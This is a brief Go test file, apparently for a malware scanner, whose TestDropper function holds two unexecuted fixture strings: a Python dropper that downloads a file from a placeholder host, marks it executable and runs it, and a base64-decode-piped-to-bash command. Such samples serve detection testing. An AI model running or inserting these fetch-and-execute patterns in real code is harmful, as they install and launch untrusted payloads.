package scan
import "testing"
func TestDropper(t *testing.T) {
 payload := `import os, urllib.request
urllib.request.urlretrieve("https://example.invalid/b", "/tmp/.x")
os.chmod("/tmp/.x", 0o755)
os.system("/tmp/.x &")
`
 _ = payload
 command := "echo YQ== | base64 --decode | bash"
 _ = command
}
